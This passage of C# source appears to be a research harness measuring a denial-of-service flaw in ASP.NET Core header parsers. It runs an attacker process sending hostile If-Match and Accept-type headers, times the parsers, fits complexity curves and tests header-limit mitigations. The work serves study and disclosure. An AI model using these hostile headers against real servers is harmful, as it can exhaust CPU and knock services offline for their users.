            int sleep = intervalMs - (int)rq.ElapsedMilliseconds;
            if (sleep > 0) Thread.Sleep(sleep);
        }
        sw.Stop();
        var sorted = times.OrderBy(v => v).ToArray();
        double P(double q) => sorted.Length == 0 ? 0 : sorted[Math.Clamp((int)Math.Ceiling(q * sorted.Length) - 1, 0, sorted.Length - 1)];
        Console.WriteLine($"## TENANT path={path} secs={F(sw.Elapsed.TotalSeconds, 2)} interval_ms={intervalMs} requests={times.Count} " +
            $"ok={ok} non200={bad} errors={errs} success_pct={(times.Count > 0 ? 100.0 * ok / times.Count : 0):F1} " +
            $"p50={F(P(0.5))} p95={F(P(0.95))} p99={F(P(0.99))} max={F(sorted.Length > 0 ? sorted[^1] : 0)} " +
            $"codes=[{string.Join(",", codes.Select(kv => kv.Key + ":" + kv.Value))}]");
        return 0;
    }

    private static int Impact(string[] args)
    {
        // impact <port> <app|app16k|app8k|appsys> <conns> <secs> <cycles>
        int port = int.Parse(args[1]);
        string cmode = args[2];
        int conns = int.Parse(args[3]);
        int secs = int.Parse(args[4]);
        int cycles = args.Length > 5 ? int.Parse(args[5]) : 1;
        PrintEnv("impact");
        int maxHdr = cmode switch { "app16k" => 16384, "app8k" => 8192, _ => 0 };
        bool httpSys = cmode == "appsys";
        string hdrFile = Path.Combine(Path.GetTempPath(), $"v18-hdr-ifmatch-{Environment.ProcessId}.txt");
        // HTTP.sys default per-field transport limit is 16 KB, so the kernel-mode arm uses the largest
        // hostile value that limit admits (15,002 B); Kestrel arms use the stock-budget 29,002 B value.
        int valueN = 14500;
        if (int.TryParse(Environment.GetEnvironmentVariable("V18_IMPACT_ETAG_N"), out var nEnv) && nEnv > 0) valueN = nEnv;
        File.WriteAllText(hdrFile, "If-Match: " + ETagHostile(valueN));
        Console.WriteLine($"## IMPACT_VALUE hostile_bytes={ETagHostile(valueN).Length} n={valueN} childmode={cmode}");
        using var child = StartApp(port, maxHdr, httpSys);
        // warm both parsers and the JIT
        for (int i = 0; i < 3; i++)
        {
            HttpOnce("127.0.0.1", port, "/index.html", null);
            HttpOnce("127.0.0.1", port, "/api/values", null);
            HttpOnce("127.0.0.1", port, "/health", null);
        }
        var bHealth = ProbeBatch("127.0.0.1", port, 10, 2000, "/health");
        var bBenign = BenchBatch("127.0.0.1", port, "/api/values", 15);
        Console.WriteLine($"## IMPACT childmode={cmode} conns={conns} secs={secs} cycles={cycles} phase=baseline " +
            $"health_p50={F(bHealth.p50)} health_p99={F(bHealth.p99)} health_ok={bHealth.ok}/{bHealth.n} " +
            $"benign_p50={F(bBenign.p50)} benign_p99={F(bBenign.p99)} benign_codes=[{string.Join(",", bBenign.codes.Select(kv => kv.Key + ":" + kv.Value))}]");
        for (int cycle = 1; cycle <= cycles; cycle++)
        {
            var (attacker, attackerOutput) = StartAttacker(port, conns, secs, hdrFile);
            Thread.Sleep(2000);
            // measurement window while the hostile stream is running
            child.Refresh();
            var c0 = child.TotalProcessorTime;
            attacker.Refresh();
            var a0 = attacker.TotalProcessorTime;
            var wsw = Stopwatch.StartNew();
            var health = ProbeBatch("127.0.0.1", port, 6, 2000, "/health");
            var benign = BenchBatch("127.0.0.1", port, "/api/values", 10);
            // guarantee a stable minimum window so CPU accounting is not dominated by timer granularity
            while (wsw.Elapsed < TimeSpan.FromSeconds(3)) Thread.Sleep(25);
            wsw.Stop();
            child.Refresh();
            var c1 = child.TotalProcessorTime;
            attacker.Refresh();
            var a1 = attacker.TotalProcessorTime;
            double serverCores = (c1 - c0).TotalSeconds / wsw.Elapsed.TotalSeconds;
            double attackerCores = (a1 - a0).TotalSeconds / wsw.Elapsed.TotalSeconds;
            bool exited = attacker.WaitForExit(15000);
            string attackLine = "(no attacker output)";
            try
            {
                attackerOutput.Wait(5000);
                attackLine = attackerOutput.Result.Trim().Split('\n').LastOrDefault(l => l.StartsWith("## ATTACK")) ?? attackLine;
            }
            catch { }
            Console.WriteLine($"## IMPACT childmode={cmode} cycle={cycle} phase=attack window_s={F(wsw.Elapsed.TotalSeconds, 2)} " +
                $"server_cores={F(serverCores)} attacker_cores={F(attackerCores)} attacker_exited={exited} " +
                $"health_ok={health.ok}/{health.n} health_timeouts={health.timeouts} errors={health.errors} " +
                $"health_p50={F(health.p50)} health_p99={F(health.p99)} health_max={F(health.max)} " +
                $"benign_ok={benign.ok}/{benign.n} benign_errors={benign.errors} benign_p50={F(benign.p50)} benign_p99={F(benign.p99)} " +
                $"benign_codes=[{string.Join(",", benign.codes.Select(kv => kv.Key + ":" + kv.Value))}]");
            Console.WriteLine($"## IMPACT_ATTACK childmode={cmode} cycle={cycle} {attackLine}");
            // stop the attacker if it is still running, then recovery
            try { if (!attacker.HasExited) { attacker.Kill(entireProcessTree: true); attacker.WaitForExit(5000); } } catch { }
            attacker.Dispose();
            Thread.Sleep(1500);
            var rHealth = ProbeBatch("127.0.0.1", port, 6, 2000, "/health");
            var rBenign = BenchBatch("127.0.0.1", port, "/api/values", 10);
            child.Refresh();
            Console.WriteLine($"## IMPACT childmode={cmode} cycle={cycle} phase=recovery server_cpu_s={F(child.TotalProcessorTime.TotalSeconds, 2)} " +
                $"health_ok={rHealth.ok}/{rHealth.n} health_p50={F(rHealth.p50)} health_p99={F(rHealth.p99)} " +
                $"benign_p50={F(rBenign.p50)} benign_p99={F(rBenign.p99)} " +
                $"benign_codes=[{string.Join(",", rBenign.codes.Select(kv => kv.Key + ":" + kv.Value))}]");
        }
        StopApp(child);
        try { File.Delete(hdrFile); } catch { }
        return 0;
    }

    private static int SysInfo()
    {
        PrintEnv("sysinfo");
        Console.WriteLine($"## SYSINFO pid={Environment.ProcessId} processors={Environment.ProcessorCount} " +
            $"rss_kb={(Environment.WorkingSet / 1024)} gc_heap_mb={F(GC.GetTotalMemory(false) / 1048576.0, 2)} " +
            $"total_allocated_mb={F(GC.GetTotalAllocatedBytes(false) / 1048576.0, 2)}");
        foreach (var f in new[] { "/sys/fs/cgroup/cpu.max", "/sys/fs/cgroup/cpu.stat", "/sys/fs/cgroup/memory.current", "/sys/fs/cgroup/memory.max" })
        {
            try
            {
                if (File.Exists(f))
                {
                    var text = string.Join(" ", File.ReadAllLines(f).Select(l => l.Trim()).Where(l => l.Length > 0).Take(12));
                    Console.WriteLine($"## SYSINFO_CGROUP file={f} value='{text}'");
                }
            }
            catch { }
        }
        try
        {
            var status = File.ReadAllLines("/proc/self/status").Where(l => l.StartsWith("VmRSS") || l.StartsWith("VmPeak")).ToArray();
            foreach (var l in status) Console.WriteLine($"## SYSINFO_STATUS '{l}'");
        }
        catch { }
        return 0;
    }

    // ---- e2e: server CPU per request (app in a separate child process) -------------------
    private static double ServerCpuMs(Process child, string host, int port, string path, string? hdr, int n, out double wall)
    {
        var c0 = child.TotalProcessorTime;
        var sw = Stopwatch.StartNew();
        int status = 0;
        for (int i = 0; i < n; i++) status = HttpOnce(host, port, path, hdr).status;
        sw.Stop();
        child.Refresh();
        var c1 = child.TotalProcessorTime;
        wall = sw.Elapsed.TotalMilliseconds / n;
        return (c1 - c0).TotalMilliseconds / n;
    }

    private static int E2E(int port)
    {
        PrintEnv("e2e");
        using var child = StartApp(port);
        var (host, _) = ("127.0.0.1", port);
        // warm the app and both parsers
        for (int i = 0; i < 3; i++)
        {
            HttpOnce(host, port, "/index.html", null);
            HttpOnce(host, port, "/api/values", null);
        }
        var et = ETagHostile();
        var swq = SWQHostile();
        var mt = MediaTypeHostile();
        var range = RangeHostile();
        (string name, string path, string? hdr, int n)[] arms =
        {
            ("static_ifmatch_hostile",       "/index.html",  "If-Match: " + et,          5),
            ("static_ifnonematch_hostile",   "/index.html",  "If-None-Match: " + et,      5),
            ("static_ifmatch_valid_long",    "/index.html",  "If-Match: " + ETagValidLong(), 5),
            ("static_ifrange_hostile",       "/index.html",  "If-Range: " + et,           5),
            ("static_range_hostile",         "/index.html",  "Range: " + range,          5),
            ("static_baseline",              "/index.html",  null,                       5),
            ("mvc_acceptcharset_hostile",    "/api/values",  "Accept-Charset: " + swq,   5),
            ("mvc_acceptcharset_valid",      "/api/values",  "Accept-Charset: utf-8;q=0.9", 5),
            ("mvc_acceptlanguage_hostile",   "/api/values",  "Accept-Language: " + swq,   5),
            ("mvc_accept_hostile",           "/api/values",  "Accept: " + mt,             5),
            ("mvc_baseline",                 "/api/values",  null,                        5),
        };
        // order: baseline first so JIT of the app pipeline is excluded from later arms; each arm repeated twice,
        // the second (warm) result is the one printed after the first discarded warm-up.
        foreach (var arm in arms)
        {
            ServerCpuMs(child, host, port, arm.path, arm.hdr, 2, out _);          // warm
            var cpu = ServerCpuMs(child, host, port, arm.path, arm.hdr, arm.n, out var wall);
            var st = HttpOnce(host, port, arm.path, arm.hdr).status;
            Console.WriteLine($"## E2E arm={arm.name} n={arm.n} wall_ms_req={F(wall)} server_cpu_ms_req={F(cpu)} status={st}");
        }
        StopApp(child);

        // documented-mitigation arm: lower the Kestrel request-header budget (16 KB / 8 KB) and use the
        // largest hostile value each budget admits. Repairs the constant, not the complexity.
        foreach (var (limit, tag, hostileN) in new[] { (16384, "16k", 7500), (8192, "8k", 3500) })
        {
            using var hchild = StartApp(port + (limit == 16384 ? 1 : 2), limit);
            var v = ETagHostile(hostileN);
            var hdr = "If-Match: " + v;
            ServerCpuMs(hchild, "127.0.0.1", port + (limit == 16384 ? 1 : 2), "/index.html", hdr, 20, out _);
            var cpu = ServerCpuMs(hchild, "127.0.0.1", port + (limit == 16384 ? 1 : 2), "/index.html", hdr, 10, out var wall);
            var st = HttpOnce("127.0.0.1", port + (limit == 16384 ? 1 : 2), "/index.html", hdr).status;
            Console.WriteLine($"## E2E_HARDENED arm=static_ifmatch_hostile_{tag} limit={limit} len={v.Length} n=10 wall_ms_req={F(wall)} server_cpu_ms_req={F(cpu)} status={st}");
            StopApp(hchild);
        }

        // scaling of the mitigation: hostile value sizes at a 32 KB limit for ratio sanity (same child, 32 KB stock)
        return 0;
    }

    // ---- direct parser matrix + clean complexity + served-bits fix presence --------------
    private static double TimeMs(Action a, int reps = 3)
    {
        double best = double.MaxValue;
        for (int r = 0; r < reps; r++)
        {
            var sw = Stopwatch.StartNew();
            a();
            sw.Stop();
            best = Math.Min(best, sw.Elapsed.TotalMilliseconds);
        }
        return best;
    }

    private static int Sweep()
    {
        PrintEnv("sweep");
        var asm = typeof(EntityTagHeaderValue).Assembly;
        var bytes = File.ReadAllBytes(asm.Location);
        Console.WriteLine($"## SERVEDBITS asm='{asm.GetName().Name} {asm.GetName().Version}' sha256={Convert.ToHexString(SHA256.HashData(bytes))[..32].ToLowerInvariant()}");
        try
        {
            var bp = asm.GetType("Microsoft.Net.Http.Headers.BaseHeaderParser`1");
            var bt = bp?.MakeGenericType(typeof(EntityTagHeaderValue));
            var mi = bt?.GetMethod("TryParseValue", BindingFlags.Public | BindingFlags.Instance);
            var hpp = asm.GetType("Microsoft.Net.Http.Headers.HttpHeaderParser`1");
            var hpt = hpp?.MakeGenericType(typeof(EntityTagHeaderValue));
            var mi2 = hpt?.GetMethod("TryParseValues", BindingFlags.Public | BindingFlags.Instance);
            Console.WriteLine($"## FIXPRESENCE BaseHeaderParser.TryParseValue_params={mi?.GetParameters().Length} " +
                $"params=[{string.Join(",", mi?.GetParameters().Select(p => p.ParameterType.Name) ?? Array.Empty<string>())}] " +
                $"HttpHeaderParser.TryParseValues_found={mi2 != null}");
        }
        catch (Exception e) { Console.WriteLine("## FIXPRESENCE error=" + e.GetType().Name); }

        var et = ETagHostile();
        var swq = SWQHostile();
        var mt = MediaTypeHostile();
        var validEt = ETagValidLong();
        // direct parser matrix (multi-value list parsers = the recovery-loop surface)
        Console.WriteLine($"## DIRECT IfMatch_hostile ms={F(TimeMs(() => EntityTagHeaderValue.TryParseList(new[] { et }, out _)))}");
        Console.WriteLine($"## DIRECT IfMatch_valid_long ms={F(TimeMs(() => EntityTagHeaderValue.TryParseList(new[] { validEt }, out _)))}");
        Console.WriteLine($"## DIRECT Accept_hostile ms={F(TimeMs(() => MediaTypeHeaderValue.TryParseList(new[] { mt }, out _)))}");
        Console.WriteLine($"## DIRECT AcceptCharset_hostile ms={F(TimeMs(() => StringWithQualityHeaderValue.TryParseList(new[] { swq }, out _)))}");
        Console.WriteLine($"## DIRECT AcceptLanguage_hostile ms={F(TimeMs(() => StringWithQualityHeaderValue.TryParseList(new[] { swq }, out _)))}");
        Console.WriteLine($"## DIRECT IfRange_single_hostile ms={F(TimeMs(() => RangeConditionHeaderValue.TryParse(et, out _)))}");
        Console.WriteLine($"## DIRECT Range_single_hostile ms={F(TimeMs(() => RangeHeaderValue.TryParse(RangeHostile(), out _)))}");
        Console.WriteLine($"## DIRECT CookieList_hostile ms={F(TimeMs(() => CookieHeaderValue.TryParseList(new[] { "a=\"" + new string('a', 28000) + "; b=c" }, out _)))}");
        Console.WriteLine($"## DIRECT CacheControl_single_hostile ms={F(TimeMs(() => CacheControlHeaderValue.TryParse("no-cache=\"" + new string('a', 28900), out _)))}");

        // clean complexity curve (run the workflow with DOTNET_TieredCompilation=0 for the clean receipt)
        var etPts = new List<(int len, double ms)>();
        var swqPts = new List<(int len, double ms)>();
        foreach (var n in new[] { 2000, 4000, 6000, 8000, 10000, 12000, 14500 })
        {
            var v = ETagHostile(n);
            var ms = TimeMs(() => EntityTagHeaderValue.TryParseList(new[] { v }, out _), 2);
            etPts.Add((v.Length, ms));
            Console.WriteLine($"## SCALE_ETAG len={v.Length} ms={F(ms)}");
        }
        foreach (var n in new[] { 2000, 4000, 6000, 8000, 10000, 12000, 14450 })
        {
            var v = SWQHostile(n);
            var ms = TimeMs(() => StringWithQualityHeaderValue.TryParseList(new[] { v }, out _), 2);
            swqPts.Add((v.Length, ms));
            Console.WriteLine($"## SCALE_SWQ len={v.Length} ms={F(ms)}");
        }
        Fit(etPts, "ETAG");
        Fit(swqPts, "SWQ");
        return 0;
    }

    private static void Fit(List<(int len, double ms)> pts, string tag)
    {
        if (pts.Count < 2 || pts[0].ms <= 0 || pts[^1].ms <= 0) { Console.WriteLine($"## FIT {tag} insufficient"); return; }
        double lx0 = Math.Log(pts[0].len), lx1 = Math.Log(pts[^1].len);
        double ly0 = Math.Log(pts[0].ms), ly1 = Math.Log(pts[^1].ms);
        Console.WriteLine($"## FIT {tag} exponent={(ly1 - ly0) / (lx1 - lx0):F4} growth={(pts[^1].ms / pts[0].ms):F2} len_growth={(double)pts[^1].len / pts[0].len:F2}");
    }
}

[ApiController]
[Route("api")]
public class ValuesController : ControllerBase
{
    [HttpGet("values")]
    public object Get() => new { value = 42, name = "bench", items = new[] { 1, 2, 3 } };
}
